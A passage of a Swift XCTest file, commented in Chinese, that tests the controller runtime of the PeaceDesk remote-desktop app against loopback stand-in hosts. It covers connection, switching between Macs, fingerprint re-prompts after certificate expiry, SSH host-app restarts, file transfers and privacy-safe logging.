import AppKit
@testable import PeaceDeskControlKit
import PeaceDeskCore
@testable import PeaceDeskHostKit
@testable import PeaceDeskLink
@testable import PeaceDeskShare
import PeaceDeskTestKit
import Foundation
import Network
import SwiftUI
import Synchronization
import XCTest

/// 主控端主窗口点下去之后，真的发生了什么。被控端在 127.0.0.1 上，系统能力都是替身。
@MainActor final class ControllerRuntimeTests: XCTestCase {
    private var stops: [() async -> Void] = []

    /// 没有应用对象时系统光标是空的，一碰就崩。只创建，不激活。
    override func setUp() async throws { Offscreen.prepare() }

    override func tearDown() async throws {
        for stop in stops { await stop() }
        stops = []
    }

    @MainActor private final class SystemCalls {
        let identity = try! DeviceIdentity.temporary()
        let prompts = Atomic(0), refusals = Atomic(0)
        var opened: [URL] = [], copied: [String] = [], airDropped: [WebPage] = [], failures: [String] = [], isAccessibilityGranted = false, isAccessibilityLimited = false
        /// 要求带到前面的窗口。不真的显示。
        var shown: [NSWindowController] = [], savedShortcuts: [Bool] = [], deviceListsShown = 0
        /// 真的带到前面时，焦点会跟着换。
        var onShow: (NSWindowController) -> Void = { _ in }
        let local = StandInDevices()
        var remoteWindow: RemoteWindowController? { shown.last { $0 is RemoteWindowController } as? RemoteWindowController }
        lazy var terminals = RemoteTerminals(folder: local.folder, sshPath: TerminalStandIn.path, makeKey: { _ in .temporary() })

        var system: ControllerRuntime.System {
            .init(computerName: "随身的 Mac",
                  unlockIdentity: { [identity] in
                      self.prompts.add(1, ordering: .relaxed)
                      guard self.refusals.load(ordering: .relaxed) == 0 else {
                          self.refusals.subtract(1, ordering: .relaxed)
                          throw LinkError.ownerDeclined
                      }
                      return identity
                  },
                  isAccessibilityGranted: { self.isAccessibilityGranted }, isAccessibilityLimitedToChosenApps: { self.isAccessibilityLimited }, requestAccessibility: {}, open: { self.opened.append($0) }, copy: { self.copied.append($0) }, sendByAirDrop: { self.airDropped.append($0) },
                  showFailure: { self.failures.append($0) }, show: { self.shown.append($0); self.onShow($0) }, showDevices: { self.deviceListsShown += 1 }, capturesSystemShortcuts: false,
                  saveCapturesSystemShortcuts: { self.savedShortcuts.append($0) })
        }
    }

    /// 敲别的端口、问有没有网络，都不去碰真的。
    nonisolated private static func inspector(_ knock: @escaping @Sendable (NWEndpoint) async -> HostInspector.Echo = { _ in .silent }) -> HostInspector {
        HostInspector(knock: knock, isOffline: { false }, isOnPrivateNetwork: { true })
    }

    private func start(_ calls: SystemCalls, book: HostBook? = nil, host: LoopbackHost? = nil, pairingPort: UInt16 = 1, inspector: HostInspector = ControllerRuntimeTests.inspector(),
                       linkLog: LinkLog? = nil, certificateLasts: TimeInterval = 3_600, identityLasts: Duration? = nil, devices: RemoteDesktop.Devices? = nil) throws -> ControllerRuntime {
        let runtime = ControllerRuntime(book: try book ?? HostBook(url: nil), system: calls.system, terminals: calls.terminals, devices: devices ?? calls.local.devices,
                                        sessionPort: host?.port ?? 1, pairingPort: pairingPort,
                                        patience: .init(untilUnreachable: .milliseconds(500), betweenAttempts: .milliseconds(100), checkInterval: .milliseconds(20),
                                                        untilInspecting: .milliseconds(100), betweenLooks: .milliseconds(100)),
                                        inspector: inspector, linkLog: linkLog, confirmationLasts: (identityLasts ?? (certificateLasts > 3_000 ? .seconds(300) : .zero), certificateLasts))
        stops.insert({
            for window in calls.shown { window.close() }
            await runtime.shutDown()
            calls.local.remove()
        }, at: 0)
        return runtime
    }

    /// 一台已经配对过、地址填好了的被控机。
    private func startPaired(addresses: [String] = ["127.0.0.1"], inspector: HostInspector = ControllerRuntimeTests.inspector(), linkLog: LinkLog? = nil,
                             certificateLasts: TimeInterval = 3_600) async throws -> (runtime: ControllerRuntime, host: LoopbackHost, calls: SystemCalls, book: HostBook) {
        let calls = SystemCalls(), host = try await LoopbackHost.start(trusting: [calls.identity]), book = try HostBook(url: nil)
        stops.append { await host.stop() }
        try book.add(host.peer, address: addresses.first ?? "")
        try book.update(host.peer.id) { $0.addresses = addresses }
        return (try start(calls, book: book, host: host, inspector: inspector, linkLog: linkLog, certificateLasts: certificateLasts), host, calls, book)
    }

    private func phase(_ runtime: ControllerRuntime, _ host: LoopbackHost) -> ConnectionPhase? { runtime.model.sessions[host.peer.id]?.phase }

    private func terminal(of userName: String) -> TerminalAccess { TerminalAccess(userName: userName, hostKeys: [], isRemoteLoginOn: true, isKeyAuthorized: false) }

    // MARK: 连接

    func testConnectingRemembersWhatWorked() async throws {
        let (runtime, host, calls, book) = try await startPaired()
        runtime.model.perform(.connect(host.peer.id))
        await expect("连上") { phase(runtime, host) == .connected }
        await expect("记下地址和时间") { runtime.model.hosts.first?.lastAddress == "127.0.0.1" && runtime.model.hosts.first?.lastConnectedAt != nil }
        XCTAssertEqual(book.hosts, runtime.model.hosts)

        let session = try XCTUnwrap(runtime.model.sessions[host.peer.id])
        await expect("终端信息") { session.terminal != nil }
        session.request.quality = .economical
        session.request.isWatching = false
        XCTAssertEqual(book.hosts.first?.request.quality, .economical)
        XCTAssertEqual(book.hosts.first?.request.isWatching, true, "最小化不是设置，下次打开要有画面")

        runtime.model.perform(.disconnect(host.peer.id))
        XCTAssertNil(runtime.model.sessions[host.peer.id])
        await expect("被控端知道是主动离开的，马上锁屏") { host.machine.now.locks == 1 }
        XCTAssertEqual(calls.prompts.load(ordering: .relaxed), 1)
    }

    /// 那台 Mac 每次连上都报自己的名字。人起过的要留着，同一台不能两个叫法。
    func testANameGivenByHandIsUsedEverywhere() async throws {
        let (runtime, host, calls, book) = try await startPaired(), id = host.peer.id
        runtime.model.perform(.rename(id, to: "客厅的 Mac"))
        runtime.model.perform(.connect(id))
        await expect("连上") { phase(runtime, host) == .connected && runtime.model.sessions[id]?.hostSystem.isEmpty == false }
        XCTAssertEqual(runtime.model.sessions[id]?.hostName, "客厅的 Mac")
        runtime.model.perform(.rename(id, to: "卧室的 Mac"))
        XCTAssertEqual(runtime.model.sessions[id]?.hostName, "卧室的 Mac", "窗口开着的也跟着改")
        try book.add(host.peer, address: "127.0.0.1")
        XCTAssertEqual(book[id]?.name, "卧室的 Mac", "重新配对过，名字还在")
        XCTAssertEqual(calls.failures, [])
    }

    /// 从程序坞或快捷网址选了正连着的那台：只把窗口带到前面，不断开重来。
    func testChoosingAMacThatIsAlreadyConnectedBringsItForward() async throws {
        let (runtime, host, calls, _) = try await startPaired(), id = host.peer.id
        runtime.model.perform(.connect(id))
        await expect("连上") { phase(runtime, host) == .connected }
        let window = try XCTUnwrap(calls.remoteWindow), session = try XCTUnwrap(runtime.model.sessions[id])
        let menu = ControllerMenu.makeDockMenu(model: runtime.model) {}
        // 交给程序坞之前，系统会把每一项问一遍，勾是那时打上的。
        menu.update()
        XCTAssertEqual(menu.items[0].state, .on)
        menu.performActionForItem(at: 0)
        XCTAssertEqual(calls.shown.map(ObjectIdentifier.init), [ObjectIdentifier(window), ObjectIdentifier(window)])
        XCTAssertTrue(runtime.model.sessions[id] === session)
        XCTAssertEqual(session.phase, .connected)
        XCTAssertEqual(calls.prompts.load(ordering: .relaxed), 1)
    }

    func testRefusingTheFingerprintStopsAndTryingAgainAsksAgain() async throws {
        let (runtime, host, calls, _) = try await startPaired()
        calls.refusals.store(1, ordering: .relaxed)
        runtime.model.perform(.connect(host.peer.id))
        await expect("说明没确认身份") { phase(runtime, host) == .ended(.notAuthenticated) }
        XCTAssertNil(host.status.controller)
        runtime.model.perform(.connect(host.peer.id))
        await expect("再点一次就连上") { phase(runtime, host) == .connected }
        XCTAssertEqual(calls.prompts.load(ordering: .relaxed), 2)
    }

    func testWithoutAnyAddressItSaysUnreachable() async throws {
        let (runtime, host, _, _) = try await startPaired(addresses: [])
        runtime.model.perform(.connect(host.peer.id))
        await expect("连不上") { phase(runtime, host) == .ended(.unreachable) }
    }

    // MARK: 几台 Mac 之间切换

    /// 开着几台 Mac 的画面。窗口从不显示，谁在前面照最近带到前面的算。
    @MainActor private final class SeveralMacs {
        let calls: SystemCalls, book: HostBook, hosts: [LoopbackHost], runtime: ControllerRuntime
        private let displays: [StandInDisplay]
        private(set) weak var front: NSWindow?

        init(_ calls: SystemCalls, _ book: HostBook, _ hosts: [LoopbackHost], start: (RemoteDesktop.Devices) throws -> ControllerRuntime) throws {
            weak var macs: SeveralMacs?
            // 每台各画各的。
            var devices = calls.local.devices, unused = hosts.map { _ in StandInDisplay() }
            (self.calls, self.book, self.hosts, displays) = (calls, book, hosts, unused)
            devices.makePicture = { try PictureView(layer: unused.removeFirst().layer, onPresented: $0) }
            devices.screen.isFocused = { $0 === macs?.front }
            runtime = try start(devices)
            macs = self
            calls.onShow = { macs?.bringToFront($0.window!) }
        }

        func bringToFront(_ window: NSWindow) {
            let old = front
            front = window
            if let old, old !== window { NotificationCenter.default.post(name: NSWindow.didResignKeyNotification, object: old) }
            NotificationCenter.default.post(name: NSWindow.didBecomeKeyNotification, object: window)
        }

        /// 打开第几台的画面，等到看得见。
        func open(_ index: Int) async throws -> RemoteWindowController {
            let id = hosts[index].peer.id
            runtime.model.perform(.connect(id))
            let window = try XCTUnwrap(calls.shown.last as? RemoteWindowController)
            await expect("第 \(index + 1) 台有画面") { self.runtime.model.sessions[id]?.hasPicture == true }
            return window
        }

        /// 在前面的窗口里按 ⌃⌥⌘`，返回带到前面来的。没有动静是 nil。
        func press() -> NSWindowController? {
            let before = calls.shown.count
            (front?.windowController as? any ControllingWindow)?.perform(.showNextMac)
            return calls.shown.count > before ? calls.shown.last : nil
        }

        func stop() { for display in displays { display.stop() } }
    }

    private func startSeveral(_ count: Int) async throws -> SeveralMacs {
        let calls = SystemCalls(), book = try HostBook(url: nil)
        var hosts: [LoopbackHost] = []
        for _ in 0..<count {
            let host = try await LoopbackHost.start(trusting: [calls.identity])
            stops.append { await host.stop() }
            hosts.append(host)
            // 端口各不相同，写在地址里。
            try book.add(host.peer, address: "127.0.0.1:\(host.port)")
        }
        let macs = try SeveralMacs(calls, book, hosts) { try start(calls, book: book, devices: $0) }
        stops.append { macs.stop() }
        return macs
    }

    func testSwitchingGoesRoundTheMacsThatAreOpen() async throws {
        let macs = try await startSeveral(3), runtime = macs.runtime
        macs.hosts[0].machine.setDisplays([FakeHostMachine.display(1, isMain: true), FakeHostMachine.display(2, name: "外接显示器")])
        let first = try await macs.open(0)
        XCTAssertFalse(runtime.model.canShowNextMac())
        XCTAssertNil(macs.press(), "只有一台")
        let third = try await macs.open(2), second = try await macs.open(1)
        macs.bringToFront(first.window!)
        XCTAssertTrue(runtime.model.canShowNextMac())
        XCTAssertTrue(macs.press() === second, "照列表里的次序，不照打开的先后")
        XCTAssertTrue(macs.press() === third)
        XCTAssertTrue(macs.press() === first, "轮回来")

        // 一台开着几个窗口的，换回来还是刚才用的那个。
        runtime.model.sessions[macs.hosts[0].peer.id]?.perform(.openScreen(2))
        let extra = try XCTUnwrap(macs.calls.shown.last as? ExtraWindowController)
        XCTAssertTrue(macs.press() === second)
        XCTAssertTrue(macs.press() === third)
        XCTAssertTrue(macs.press() === extra)
        // 换一个装作缩在程序坞里的，不真的缩。
        let window = extra.window, secondWindow = second.window
        extra.window = DockedWindow()
        second.window = DockedWindow()
        XCTAssertTrue(runtime.model.canShowNextMac())
        macs.bringToFront(third.window!)
        XCTAssertTrue(macs.press() === first, "缩起来的跳过，还有别的窗口")
        XCTAssertTrue(macs.press() === third, "整台都缩起来的也跳过")
        extra.window = window

        runtime.model.perform(.disconnect(macs.hosts[2].peer.id))
        XCTAssertFalse(runtime.model.canShowNextMac())
        macs.bringToFront(first.window!)
        XCTAssertNil(macs.press(), "只剩一台没缩起来")
        second.window = secondWindow
        macs.bringToFront(second.window!)
        // 「我的 Mac」在前面时，从第一台开始。
        runtime.model.perform(.showNextMac)
        XCTAssertTrue(macs.front === first.window)
        XCTAssertEqual(macs.calls.failures, [])
    }

    /// 换走的那一下，⌃⌥⌘ 和别的键都还按着。键盘过不过去，看那台自己是不是在控制。
    func testKeysAreLiftedOnTheMacThatIsLeft() async throws {
        let macs = try await startSeveral(2), windows = [try await macs.open(0), try await macs.open(1)], machines = macs.hosts.map(\.machine)
        let sessions = try macs.hosts.map { try XCTUnwrap(macs.runtime.model.sessions[$0.peer.id]) }, keyboard = FakeKeyboard()
        func picture(_ index: Int) throws -> RemoteScreenView {
            func find(_ view: NSView) -> RemoteScreenView? { view as? RemoteScreenView ?? view.subviews.lazy.compactMap(find).first }
            return try XCTUnwrap(windows[index].window?.contentView.flatMap(find))
        }
        /// 第二台那边还按着的键。
        func held() -> [UInt16] {
            var held = HeldInputs()
            for event in machines[1].now.events { _ = held.apply(event) }
            return held.keys
        }
        await expect("后开的在控制") { sessions.map(\.isControlling) == [false, true] }
        let second = try picture(1)
        second.keyDown(with: NSEvent(cgEvent: keyboard.press(0x00))!)
        for code in [FakeKeyboard.control, FakeKeyboard.option, FakeKeyboard.command] { second.flagsChanged(with: NSEvent(cgEvent: keyboard.press(code))!) }
        await expect("按到那边了") { held().count == 4 }
        XCTAssertTrue(second.performKeyEquivalent(with: NSEvent(cgEvent: keyboard.press(0x32))!))
        XCTAssertTrue(macs.front === windows[0].window)
        await expect("那边全松开了") { held().isEmpty }
        await expect("键盘过来了") { sessions.map(\.isControlling) == [true, false] }
        XCTAssertFalse(machines[1].now.events.contains { if case .key(0x32, _, _, _) = $0 { true } else { false } }, "这个键不送过去")

        // 人自己收回了键盘的那台，换回去也不接管。
        sessions[0].perform(.stopControlling)
        XCTAssertTrue(macs.press() === windows[1])
        await expect("第二台接着控制") { sessions.map(\.isControlling) == [false, true] }
        XCTAssertTrue(macs.press() === windows[0])
        await pause(100)
        XCTAssertEqual(sessions.map(\.isControlling), [false, false])
    }

    // MARK: 它自己说的地址

    /// 配对多半在家里做，那时只知道局域网地址。出了门要用的地址，由那台 Mac 自己说。
    func testWhatTheHostSaysAboutItselfIsRemembered() async throws {
        let (runtime, host, _, book) = try await startPaired(), id = host.peer.id
        host.machine.arrange { $0.privateNetworkAddresses = ["100.64.0.9"] }
        runtime.model.perform(.connect(id))
        await expect("欢迎里说的") { book[id]?.learnedAddresses == ["100.64.0.9"] }
        XCTAssertEqual(book[id]?.macModel, host.machine.now.macModel)
        XCTAssertEqual(book[id]?.hostVersion, "1.2")
        XCTAssertEqual(book[id]?.addresses, ["127.0.0.1"], "和手填的分开")
        host.machine.arrange { $0.privateNetworkAddresses = ["100.64.0.10", "192.168.1.5"] }
        await expect("后来变了") { book[id]?.learnedAddresses == ["100.64.0.10"] }
        XCTAssertEqual(runtime.model.hosts, book.hosts)
    }

    func testTheHostIsFoundAtTheAddressItSaid() async throws {
        let (runtime, host, _, book) = try await startPaired(addresses: [])
        // 平时只会记下私有网络的地址，这里直接写进去。
        try book.update(host.peer.id) { $0.learnedAddresses = ["127.0.0.1"] }
        runtime.model.perform(.connect(host.peer.id))
        await expect("连上") { phase(runtime, host) == .connected }
    }

    // MARK: 连不上的时候

    /// 家里的地址在别处是别人的机器，它也装着 PeaceDesk。它有回音不等于那台 Mac 回来了，不然会一遍遍地去连。
    func testAnotherMachineAnsweringIsNotTakenForTheHost() async throws {
        let knocked = Mutex<Set<NWEndpoint>>([])
        let (runtime, host, calls, book) = try await startPaired(addresses: [], inspector: Self.inspector { endpoint in
            knocked.withLock { _ = $0.insert(endpoint) }
            return .answers
        })
        let stranger = try await LoopbackHost.start(trusting: [calls.identity])
        stops.append { await stranger.stop() }
        try book.update(host.peer.id) { $0.addresses = ["127.0.0.1:\(stranger.port)"] }
        runtime.model.perform(.connect(host.peer.id))
        await expect("连不上，也查过了") { phase(runtime, host) == .ended(.unreachable) && runtime.model.sessions[host.peer.id]?.unreachableReason != nil }
        await pause(300)
        XCTAssertEqual(phase(runtime, host), .ended(.unreachable))
        XCTAssertEqual(runtime.model.sessions[host.peer.id]?.unreachableReason, .silent)
        XCTAssertFalse(knocked.withLock { $0.contains(stranger.endpoint) })
        // 「屏幕共享」也不能带着家里的用户名去找别人的机器。
        try book.update(host.peer.id) { $0.addresses.append("192.0.2.10") }
        runtime.model.perform(.openScreenSharing(host.peer.id))
        await expect("打开") { calls.opened.map(\.absoluteString) == ["vnc://192.0.2.10"] }
        XCTAssertFalse(knocked.withLock { $0.contains(.hostPort(host: "127.0.0.1", port: 5_900)) }, "也不去敲别人的门")
    }

    /// 那台 Mac 开着、PeaceDeskHost 退出了。终端授权过的话，不用到它跟前去。
    func testTheHostAppIsStartedOverSSHAndTheSessionComesBack() async throws {
        let (runtime, host, calls, book) = try await startPaired(), id = host.peer.id
        runtime.model.perform(.connect(id))
        await expect("终端信息") { runtime.model.sessions[id]?.terminal != nil }
        let session = try XCTUnwrap(runtime.model.sessions[id])
        session.perform(.authorizeTerminal)
        await expect("授权好了") { book.hosts.first?.terminal?.isKeyAuthorized == true }
        await host.stop()
        await expect("断了") { if case .reconnecting = session.phase { true } else { false } }

        let ssh = calls.local.folder.appending(path: "ssh")
        try Data("exit 113".utf8).write(to: ssh.appending(path: "behavior"))
        session.perform(.startHostApp)
        XCTAssertEqual(session.hostCall, .calling, "按下去要有反应")
        await expect("没成，说清楚为什么") { if case .failed(let reason) = session.hostCall { reason.hasPrefix("没能把 PeaceDeskHost 叫起来：") } else { false } }
        session.perform(.reconnect)
        XCTAssertNil(session.hostCall, "人接着做别的了")

        try Data("touch \"$dir/started\"".utf8).write(to: ssh.appending(path: "behavior"))
        session.perform(.startHostApp)
        await expect("命令运行了") { FileManager.default.fileExists(atPath: ssh.appending(path: "started").path) }
        let back = try await host.restarted()
        stops.insert({ await back.stop() }, at: 0)
        await expect("接着自己连回去") { session.phase == .connected && session.hostCall == nil }
        XCTAssertEqual(calls.prompts.load(ordering: .relaxed), 1)
    }

    /// 那台 Mac 上点过「停止接受连接」。命令每次都成，它重新打开以后还是不接受，以前就又回到「把它叫起来」，可以一直循环。
    func testAHostThatStoppedAcceptingIsNotCalledOverAndOver() async throws {
        let (runtime, host, calls, book) = try await startPaired(inspector: Self.inspector { _ in .refused }), id = host.peer.id
        runtime.model.perform(.connect(id))
        await expect("终端信息") { runtime.model.sessions[id]?.terminal != nil }
        let session = try XCTUnwrap(runtime.model.sessions[id]), wording = RemoteStatusWording(model: session, window: RemoteWindowState())
        session.perform(.authorizeTerminal)
        await expect("授权好了") { book.hosts.first?.terminal?.isKeyAuthorized == true }
        await host.stop()
        await expect("查出来了") { session.unreachableReason == .hostNotRunning }
        XCTAssertEqual(wording.card?.detours.first?.title, "把它叫起来")

        try Data("exit 0".utf8).write(to: calls.local.folder.appending(path: "ssh/behavior"))
        session.perform(.startHostApp)
        await expect("叫起来了，还是连不上") { session.hostCall == .started }
        await expect("说出该做什么") { wording.card?.detail?.contains("恢复接受连接") == true }
        XCTAssertEqual(wording.card?.detours.map(\.title), ["打开屏幕共享", "拷贝解锁命令"])
    }

    /// 还没授权过钥匙，就让人自己在终端里登录。命令替他拷好。
    func testWithoutTheKeyThePersonRunsTheCommand() async throws {
        let (runtime, host, calls, _) = try await startPaired(), id = host.peer.id
        runtime.model.perform(.connect(id))
        await expect("终端信息") { runtime.model.sessions[id]?.terminal != nil }
        let session = try XCTUnwrap(runtime.model.sessions[id])
        session.perform(.startHostApp)
        XCTAssertEqual(calls.copied, [HostAppStarter.command])
        XCTAssertTrue(calls.shown.last is TerminalWindowController)
        guard case .failed(let reason) = session.hostCall else { return XCTFail("没说要人做什么") }
        XCTAssertTrue(reason.contains("粘贴"), reason)
    }

    /// 要在另一台 Mac 上打开：拷走的是完整的网址，不是界面上缩短了的。
    func testTheAddressForTheOtherMacGoesOutWhole() throws {
        let calls = SystemCalls(), runtime = try start(calls)
        runtime.model.perform(.copyAddress(.guide))
        XCTAssertEqual(calls.copied, [WebPage.guide.url.absoluteString])
        runtime.model.perform(.sendAddressByAirDrop(.guide))
        XCTAssertEqual(calls.airDropped, [.guide])
    }

    func testAHostThatWasNeverReachedCannotBeStartedFromHere() async throws {
        let (runtime, host, calls, _) = try await startPaired(addresses: [])
        runtime.model.perform(.connect(host.peer.id))
        await expect("连不上") { phase(runtime, host) == .ended(.unreachable) }
        let session = try XCTUnwrap(runtime.model.sessions[host.peer.id])
        session.perform(.startHostApp)
        XCTAssertNotNil(session.hostCall)
        XCTAssertEqual(calls.copied, [])
        XCTAssertFalse(calls.shown.last is TerminalWindowController)
    }

    /// 传完自己刷新文件夹，不是人点的。人早就走开了的话，指纹框会一直停在那里。
    func testRefreshingTheFolderAfterATransferNeverAsksForTheFingerprint() async throws {
        let (runtime, host, calls, _) = try await startPaired(certificateLasts: 605), id = host.peer.id
        let home = calls.local.folder.appending(path: "那台 Mac"), file = calls.local.folder.appending(path: "发过去.txt"), isSlow = Atomic(false)
        try FileManager.default.createDirectory(at: home.appending(path: "文稿"), withIntermediateDirectories: true)
        try Data("内容".utf8).write(to: file)
        let server = FileServer(roots: [home], dropFolder: home.appending(path: "Downloads/PeaceDesk"))
        host.machine.arrange {
            $0.serveFiles = {
                // 传了很久，等传完证书已经过期了，人也走开了。
                if isSlow.load(ordering: .relaxed) { try? await Task.sleep(for: .milliseconds(5_500)) }
                await server.serve($0)
            }
        }
        runtime.model.perform(.connect(id))
        await expect("连上") { phase(runtime, host) == .connected }
        let session = try XCTUnwrap(runtime.model.sessions[id]), files = session.files
        files.perform(.open(path: home.appending(path: "文稿").path))
        await expect("打开文件夹") { files.path.hasSuffix("文稿") && !files.isLoading }
        isSlow.store(true, ordering: .relaxed)
        files.perform(.send([file], into: files.path))
        await expect("传完", within: 12) { files.transfers.first?.state == .finished }
        await pause(300)
        XCTAssertEqual(calls.prompts.load(ordering: .relaxed), 1)
        XCTAssertNil(files.problem, "人没有要它刷新，没刷成不用说")
        XCTAssertFalse(files.isLoading)
    }

    /// 连接用的证书半天过期。剪贴板每秒都会自己去连，那时人可能根本不在，不能突然弹出指纹框。
    func testOnlyAPersonsActionAsksForTheFingerprintAgain() async throws {
        let (runtime, host, calls, _) = try await startPaired(certificateLasts: 605), id = host.peer.id
        func prompts() -> Int { calls.prompts.load(ordering: .relaxed) }
        runtime.model.perform(.connect(id))
        await expect("连上") { phase(runtime, host) == .connected }
        let session = try XCTUnwrap(runtime.model.sessions[id])
        // 剩下不到十分钟就当作过期。
        await pause(5_500)
        session.sendsClipboard = true
        await expect("剪贴板停下来等人") { session.waitsForOwner }
        await pause(1_200)
        XCTAssertEqual(session.phase, .connected, "画面还好好的")
        XCTAssertEqual(prompts(), 1, "它每秒都会再试，一次都不能弹")

        session.perform(.reconnect)
        await expect("人点了才弹") { prompts() == 2 && !session.waitsForOwner && session.phase == .connected }
    }

    /// 早上连的，下午想把另一块屏也开出来，证书已经过期了。
    func testOpeningAnotherScreenAsksForTheFingerprintAgain() async throws {
        let (runtime, host, calls, _) = try await startPaired(certificateLasts: 605), id = host.peer.id
        host.machine.setDisplays([FakeHostMachine.display(1, isMain: true), FakeHostMachine.display(2)])
        runtime.model.perform(.connect(id))
        await expect("连上") { phase(runtime, host) == .connected }
        let session = try XCTUnwrap(runtime.model.sessions[id])
        await expect("看得到两块屏") { session.displays.count == 2 }
        await pause(5_500)
        session.perform(.openScreen(2))
        await expect("人点了就弹，按过就有画面") { (calls.shown.last as? ExtraWindowController)?.screen.picture == .live }
        XCTAssertEqual(calls.prompts.load(ordering: .relaxed), 2)
        XCTAssertFalse(session.waitsForOwner)
    }

    /// 早上连的，晚上还在传大文件，线路断一下就自己好了。这时证书已经过期，以前整批算失败，人回来要自己找到原文件再拖一遍。
    func testATransferWaitsForTheFingerprintInsteadOfFailing() async throws {
        let (runtime, host, calls, _) = try await startPaired(certificateLasts: 605), id = host.peer.id, home = calls.local.folder.appending(path: "home"), file = calls.local.folder.appending(path: "大文件.bin")
        try FileManager.default.createDirectory(at: home, withIntermediateDirectories: true)
        try Data(repeating: 7, count: 100_000).write(to: file)
        let server = FileServer(roots: [home], dropFolder: home.appending(path: "Downloads/PeaceDesk")), isFirst = Atomic(true)
        host.machine.arrange {
            $0.serveFiles = { channel in
                // 传到一半，证书过期以后才断的线。
                guard isFirst.exchange(false, ordering: .relaxed) else { return await server.serve(channel) }
                await pause(5_500)
            }
        }
        runtime.model.perform(.connect(id))
        await expect("连上") { phase(runtime, host) == .connected }
        let session = try XCTUnwrap(runtime.model.sessions[id])
        session.files.perform(.send([file]))
        await expect("等人按指纹", within: 10) { session.waitsForOwner }
        await pause(1_000)
        XCTAssertEqual(session.files.transfers.first?.state, .waitingToResume)
        XCTAssertEqual(session.phase, .connected)
        XCTAssertEqual(calls.prompts.load(ordering: .relaxed), 1, "人不一定在，不能弹")

        calls.refusals.store(1, ordering: .relaxed)
        session.perform(.reconnect)
        await expect("人点了才弹") { calls.prompts.load(ordering: .relaxed) == 2 }
        await pause(300)
        XCTAssertEqual(session.files.transfers.first?.state, .waitingToResume, "点了取消，还接着等")
        session.perform(.reconnect)
        await expect("按过就接着传完", within: 8) { session.files.transfers.first?.state == .finished }
        XCTAssertEqual(calls.prompts.load(ordering: .relaxed), 3)
        XCTAssertEqual(try Data(contentsOf: home.appending(path: "Downloads/PeaceDesk/大文件.bin")), try Data(contentsOf: file))
    }

    /// 日志里只有数字。人会把它发给别人看。
    func testEachSessionLeavesOneLineWithoutNamesOrAddresses() async throws {
        let folder = FileManager.default.temporaryDirectory.appending(path: "peacedesk-log-\(UUID().uuidString)"), url = folder.appending(path: "link.log")
        stops.append { try? FileManager.default.removeItem(at: folder) }
        let (runtime, host, _, _) = try await startPaired(linkLog: LinkLog(url: url)), id = host.peer.id
        runtime.model.perform(.connect(id))
        await expect("连上") { phase(runtime, host) == .connected }
        runtime.model.perform(.disconnect(id))
        await expect("记了一行") { FileManager.default.fileExists(atPath: url.path) }
        let line = try String(contentsOf: url, encoding: .utf8)
        XCTAssertEqual(line.filter(\.isNewline).count, 1)
        XCTAssertTrue(line.contains("局域网") && line.contains("断线 0 次") && line.contains("这边断开的"), line)
        for secret in ["127.0.0.1", "被控", "书房", "\(id)"] { XCTAssertFalse(line.contains(secret), line) }
        XCTAssertEqual(LinkLog(url: url).recentLinks().count, 1)
    }

    // MARK: 反馈问题

    /// 先给人看，点了才拷、才打开网页。
    func testAProblemReportIsShownBeforeItIsCopied() throws {
        let calls = SystemCalls(), runtime = try start(calls)
        runtime.model.perform(.reportProblem)
        let first = try XCTUnwrap(calls.shown.last?.window), screen = Offscreen(first)
        XCTAssertTrue(screen.says("由你自己粘贴、自己发出"))
        // 滚动视图里可选中的文字，按辅助功能读不出来。
        let text = try XCTUnwrap((first.contentViewController as? NSHostingController<ProblemReportView>)?.rootView.text)
        XCTAssertTrue(text.hasPrefix("这台 Mac：PeaceDesk"), text)
        XCTAssertEqual(calls.copied, [])
        XCTAssertEqual(calls.opened, [])
        screen.press("拷贝并打开")
        XCTAssertEqual(calls.copied, [text], "看到的和拷走的是同一份")
        XCTAssertEqual(calls.opened, [WebPage.newIssue.url])

        runtime.model.perform(.reportProblem)
        let second = try XCTUnwrap(calls.shown.last?.window)
        XCTAssertFalse(second === first, "每次都重新拼")
        Offscreen(second).press("取消")
        XCTAssertEqual(calls.copied.count, 1)
        XCTAssertEqual(calls.opened.count, 1)
    }

    func testThereIsOneSettingsWindow() throws {
        let calls = SystemCalls(), runtime = try start(calls)
        for _ in 0..<2 { runtime.model.perform(.showSettings) }
        XCTAssertEqual(calls.shown.count, 2)
        XCTAssertTrue(calls.shown[0] is SettingsWindowController)
        XCTAssertTrue(calls.shown[0] === calls.shown[1], "开着的那个带到前面来")
    }

    /// 授权只能到「系统设置」里去给。给完切回来，开着的「设置」要马上跟着变。
    func testTheSettingsWindowLooksAgainWhenTheAppComesBack() throws {
        let calls = SystemCalls(), runtime = try start(calls)
        runtime.model.perform(.setCapturesSystemShortcuts(true))
        runtime.model.perform(.showSettings)
        let screen = Offscreen(try XCTUnwrap(calls.shown.last?.window))
        XCTAssertTrue(screen.says("还没生效"), "\(screen.texts)")
        for (isGranted, isLimited, says) in [(true, false, "控制的时候在那边起作用"), (false, true, "只放行了几个 App"), (true, false, "控制的时候在那边起作用"), (false, false, "还没生效：要先给 PeaceDesk")] {
            (calls.isAccessibilityGranted, calls.isAccessibilityLimited) = (isGranted, isLimited)
            // 应用回到前面时，系统会来问这一句。
            runtime.refreshPermissions()
            screen.settle()
            XCTAssertTrue(screen.says(says), "\(screen.texts)")
        }
    }

    func testHelpOpensOurOwnPages() throws {
        let calls = SystemCalls(), runtime = try start(calls)
        for page in WebPage.allCases { runtime.model.perform(.openWebPage(page)) }
        XCTAssertEqual(calls.opened, WebPage.allCases.map(\.url))
    }

    // MARK: 列表上的通不通

    func testTheListSaysWhichMacsAnswerOnThePrivateNetwork() async throws {
        let echo = Mutex<HostInspector.Echo?>(nil)
        let (runtime, host, calls, _) = try await startPaired(addresses: ["100.64.0.9"], inspector: Self.inspector { _ in
            while !Task.isCancelled {
                if let echo = echo.withLock({ $0 }) { return echo }
                await pause(5)
            }
            return .silent
        }), id = host.peer.id
        func watchAgain() {
            runtime.model.perform(.watchReach(false))
            runtime.model.perform(.watchReach(true))
        }
        XCTAssertEqual(runtime.model.reach, [:])
        runtime.model.perform(.watchReach(true))
        await expect("正在试") { runtime.model.reach == [id: .trying] }
        runtime.model.perform(.watchReach(false))
        XCTAssertEqual(runtime.model.reach, [:], "没试完就不看了，不能一直停在「正在试」")
        echo.withLock { $0 = .refused }
        watchAgain()
        await expect("开着，没在运行") { runtime.model.reach == [id: .hostNotRunning] }
        echo.withLock { $0 = .answers }
        watchAgain()
        await expect("能连") { runtime.model.reach == [id: .reachable] }
        runtime.model.perform(.watchReach(false))
        XCTAssertEqual(runtime.model.reach, [:], "不看了就不知道了，不能一直挂着几个钟头以前的绿点")
        runtime.nearbyChanged([.init(host: NearbyHost(id: id, name: "书房的 Mac"), endpoint: host.endpoint, address: nil)])
